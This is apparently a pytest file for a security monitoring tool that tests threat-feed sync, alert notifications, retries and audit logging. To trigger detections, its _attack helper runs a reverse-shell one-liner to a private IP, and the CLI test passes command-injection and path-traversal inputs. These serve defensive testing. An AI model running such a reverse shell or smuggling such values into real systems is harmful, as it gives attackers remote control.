"""H5 everyday operations: scheduled feed/KEV sync, alert and health notifications (webhook + e-mail)."""
import importlib.util
import json
import socketserver
import threading
from datetime import datetime, timedelta, timezone
from pathlib import Path

import httpx
import pytest
from test_alert_grouping_sequence import Endpoint, _guess_password

_ROOT = Path(__file__).resolve().parents[1]


def _load(name):
    spec = importlib.util.spec_from_file_location(name, _ROOT / "tools" / "ops" / f"{name}.py")
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


feed_sync = _load("feed_sync")
notifier = _load("alert_notifier")

FEODO = json.dumps([{"ip_address": "203.0.113.9", "status": "online", "malware": "QakBot"}]).encode()
URLHAUS = b"# header\n1,2026-12-17,http://bad.example/a.exe,online,,malware_download,exe,link,reporter\n"
KEV = b'{"vulnerabilities":[{"cveID":"CVE-2024-3094","dateAdded":"2024-03-29","vendorProject":"XZ"}]}'


def _client(handler):
    return httpx.Client(transport=httpx.MockTransport(handler), follow_redirects=False)


def _feeds(request):
    body = {"feodotracker.abuse.ch": FEODO, "urlhaus.abuse.ch": URLHAUS, "www.cisa.gov": KEV}.get(request.url.host)
    return httpx.Response(200, content=body) if body else httpx.Response(404)


# --- scheduled feed sync ---------------------------------------------------------------------------
def test_feed_sync_runs_every_feed_and_kev_through_the_services(api_env):
    client = _client(_feeds)
    results = feed_sync.run("tenant_default", "user_a", ["all"], kev=True, feed_client=client, kev_client=client)
    assert [(name, ok) for name, _r, ok in results] == [
        ("feed abusech_feodo", True), ("feed abusech_urlhaus", True), ("CISA KEV", True)]
    assert results[0][1]["stored"] == 1 and results[2][1]["stored"] == 1


def test_feed_sync_reports_failures_and_unknown_feeds(api_env):
    results = feed_sync.run("tenant_default", "user_a", ["abusech_feodo", "no_such_feed"], kev=False,
                            feed_client=_client(lambda r: httpx.Response(503)))
    assert [ok for _n, _r, ok in results] == [False, False]
    assert results[0][1]["status"] == "failed" and "Unknown feed" in results[1][1]


def test_feed_sync_cli_validates_input():
    for bad in (["--tenant", "x;rm"], ["--tenant", "t", "--feeds", "../etc"]):
        with pytest.raises(SystemExit):
            feed_sync.main(bad)


# --- notifier settings -----------------------------------------------------------------------------
def test_settings_require_tls_a_channel_and_a_private_file(tmp_path):
    good = notifier.check_settings({"NOTIFY_WEBHOOK_URL": "https://hooks.slack.com/services/T0/B0/SECRET"})
    assert good["NOTIFY_WEBHOOK_KIND"] == "slack" and good["NOTIFY_MIN_SEVERITY"] == "high"
    assert notifier.describe_channels(good) == ["slack webhook at hooks.slack.com"]  # the secret path is never shown
    for bad in ({}, {"NOTIFY_WEBHOOK_URL": "http://hooks.example.com/x"}, {"NOTIFY_WEBHOOK_URL": "https://x", "NOTIFY_WEBHOOK_KIND": "irc"},
                {"NOTIFY_SMTP_HOST": "smtp.example.com"}, {"NOTIFY_WEBHOOK_URL": "https://x", "NOTIFY_MIN_SEVERITY": "urgent"}):
        with pytest.raises(SystemExit):
            notifier.check_settings(bad)
    loose = tmp_path / "notify.env"
    loose.write_text("NOTIFY_WEBHOOK_URL=https://hooks.slack.com/x\n")
    loose.chmod(0o644)
    with pytest.raises(SystemExit, match="chmod 600"):
        notifier.load_settings(loose)
    loose.chmod(0o600)
    assert notifier.load_settings(loose)["NOTIFY_WEBHOOK_URL"].startswith("https://")


def test_message_contents():
    alerts = [{"alert_id": "a1", "severity": "critical", "detected_at": "2026-12-17T10:00:00.000Z",
               "title": "Attack story: password guessed, then suspicious activity",
               "entities": {"host": "vm", "user": "labvictim", "source_ip": "192.168.159.145"}},
              {"alert_id": "a2", "severity": "high", "detected_at": "2026-12-17T10:00:01.000Z", "title": "Reverse shell command",
               "entities": {}}]
    assert notifier.subject_for(alerts) == "SENTINEL CRITICAL: Attack story: password guessed, then suspicious activity (+1 more)"
    lines = notifier.alert_lines(alerts, "https://sentinel.test")
    assert lines[0].endswith("— machine vm, user labvictim, from 192.168.159.145 (2026-12-17 10:00:00 UTC)")
    assert lines[-1] == "Open SENTINEL: https://sentinel.test/#threat-detection"
    assert notifier.webhook_body("slack", "s", ["l"]) == {"text": "s\nl"}
    assert notifier.webhook_body("json", "s", ["l"], alerts)["alerts"][0]["alert_id"] == "a1"


# --- one cycle against SENTINEL --------------------------------------------------------------------
class Recorder:
    def __init__(self, fail_after=None):
        self.bodies, self.fail_after = [], fail_after

    def __call__(self, request):
        if self.fail_after is not None and len(self.bodies) >= self.fail_after:
            return httpx.Response(500)
        self.bodies.append(json.loads(request.content))
        return httpx.Response(200)


SETTINGS = notifier.check_settings({"NOTIFY_WEBHOOK_URL": "https://hooks.example.com/services/SECRET", "NOTIFY_WEBHOOK_KIND": "json",
                                    "NOTIFY_SILENT_MINUTES": "30"})


def _attack(api_env, tmp_path):
    client, _token, _ = api_env
    _guess_password(client, tmp_path)
    endpoint = Endpoint(client, tmp_path)
    endpoint.run("bash -i >& /dev/tcp/192.168.159.145/4444 0>&1")


def test_new_high_alerts_are_sent_once(api_env, tmp_path):
    start = {"after": "2000-01-01T00:00:00.000Z", "silent": []}
    _attack(api_env, tmp_path)
    recorder = Recorder()
    state, error = notifier.cycle(SETTINGS, "tenant_default", "user_a", start, client=_client(recorder))
    assert error is None and len(recorder.bodies) == 1
    titles = {a["title"] for a in recorder.bodies[0]["alerts"]}
    assert {"Successful login after repeated failures", "Reverse shell command",
            "Attack story: password guessed, then suspicious activity"} <= titles
    assert all(a["severity"] in ("high", "critical") for a in recorder.bodies[0]["alerts"])  # low/info are not sent
    again, error = notifier.cycle(SETTINGS, "tenant_default", "user_a", state, client=_client(recorder))
    assert error is None and len(recorder.bodies) == 1 and again["after"] == state["after"]  # nothing sent twice


def test_failed_delivery_is_retried_and_partial_progress_kept(api_env, tmp_path, monkeypatch):
    monkeypatch.setattr(notifier, "BATCH", 1)  # one alert per message, so a later message can fail
    _attack(api_env, tmp_path)
    start = {"after": "2000-01-01T00:00:00.000Z", "silent": []}
    flaky = Recorder(fail_after=1)
    state, error = notifier.cycle(SETTINGS, "tenant_default", "user_a", start, client=_client(flaky))
    assert error is not None and "hooks.example.com" in str(error) and "SECRET" not in str(error)
    assert len(flaky.bodies) == 1 and state["after"] != start["after"]  # the first message counts as delivered
    healthy = Recorder()
    state, error = notifier.cycle(SETTINGS, "tenant_default", "user_a", state, client=_client(healthy))
    first = [a["alert_id"] for a in flaky.bodies[0]["alerts"]]
    rest = [a["alert_id"] for body in healthy.bodies if body.get("alerts") for a in body["alerts"]]
    from backend.database.connection import get_connection
    connection = get_connection()
    try:
        expected = {row["alert_id"] for row in connection.execute(
            "SELECT alert_id FROM detection_alerts WHERE severity IN ('high','critical')").fetchall()}
    finally:
        connection.close()
    assert error is None and len(expected) >= 3
    assert sorted(first + rest) == sorted(expected)  # every alert delivered exactly once: none skipped, none twice


def test_collector_silent_and_back_messages(api_env, tmp_path):
    _attack(api_env, tmp_path)
    recorder = Recorder()
    later = datetime.now(timezone.utc) + timedelta(minutes=45)
    state, _ = notifier.cycle(SETTINGS, "tenant_default", "user_a", {"after": "2999-01-01T00:00:00.000Z", "silent": []},
                              now=later, client=_client(recorder))
    assert recorder.bodies[-1]["subject"].startswith("SENTINEL health: ") and len(state["silent"]) == 2  # SSH + auditd
    assert all(line.startswith(("Collector silent", "Open SENTINEL")) for line in recorder.bodies[-1]["lines"])
    state, _ = notifier.cycle(SETTINGS, "tenant_default", "user_a", state, now=later, client=_client(recorder))
    assert len(recorder.bodies) == 1  # still silent: no repeat
    state, _ = notifier.cycle(SETTINGS, "tenant_default", "user_a", state, client=_client(recorder))
    assert "collector(s) back" in recorder.bodies[-1]["subject"] and state["silent"] == []


def test_deliveries_are_audited(api_env, tmp_path):
    from backend.database.connection import get_connection
    _attack(api_env, tmp_path)
    notifier.cycle(SETTINGS, "tenant_default", "user_a", {"after": "2000-01-01T00:00:00.000Z", "silent": []}, client=_client(Recorder()))
    connection = get_connection()
    try:
        rows = connection.execute("SELECT reason FROM audit_events WHERE action='notification.sent'").fetchall()
    finally:
        connection.close()
    assert rows and "json webhook at hooks.example.com" in rows[0]["reason"] and "SECRET" not in rows[0]["reason"]


# --- e-mail ----------------------------------------------------------------------------------------
class _SMTP(socketserver.StreamRequestHandler):
    received = []

    def handle(self):
        self.wfile.write(b"220 test ESMTP\r\n")
        data = False
        lines = []
        while True:
            line = self.rfile.readline()
            if not line:
                return
            if data:
                if line in (b".\r\n", b".\n"):
                    _SMTP.received.append(b"".join(lines).decode())
                    data, lines = False, []
                    self.wfile.write(b"250 queued\r\n")
                else:
                    lines.append(line)
                continue
            command = line.strip().upper()
            if command.startswith((b"EHLO", b"HELO")):
                self.wfile.write(b"250-test\r\n250 OK\r\n")  # no STARTTLS: allowed only for this machine
            elif command == b"DATA":
                data = True
                self.wfile.write(b"354 go\r\n")
            elif command == b"QUIT":
                self.wfile.write(b"221 bye\r\n")
                return
            else:
                self.wfile.write(b"250 OK\r\n")


def test_email_delivery_and_tls_requirement():
    server = socketserver.TCPServer(("127.0.0.1", 0), _SMTP)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    try:
        settings = notifier.check_settings({"NOTIFY_SMTP_HOST": "127.0.0.1", "NOTIFY_SMTP_PORT": str(server.server_address[1]),
                                            "NOTIFY_EMAIL_FROM": "sentinel@lab.test", "NOTIFY_EMAIL_TO": "soc@lab.test"})
        notifier.deliver(settings, "SENTINEL HIGH: Reverse shell command", ["line one", "Open SENTINEL: https://sentinel.test"])
        assert "Subject: SENTINEL HIGH: Reverse shell command" in _SMTP.received[-1] and "line one" in _SMTP.received[-1]
        remote = {**settings, "NOTIFY_SMTP_HOST": "smtp.example.com"}
        import smtplib
        real = smtplib.SMTP
        smtplib.SMTP = lambda host, port, timeout: real("127.0.0.1", server.server_address[1], timeout=timeout)
        try:
            with pytest.raises(notifier.NotifyError, match="no STARTTLS"):
                notifier.deliver(remote, "s", ["l"])
        finally:
            smtplib.SMTP = real
    finally:
        server.shutdown()
        server.server_close()
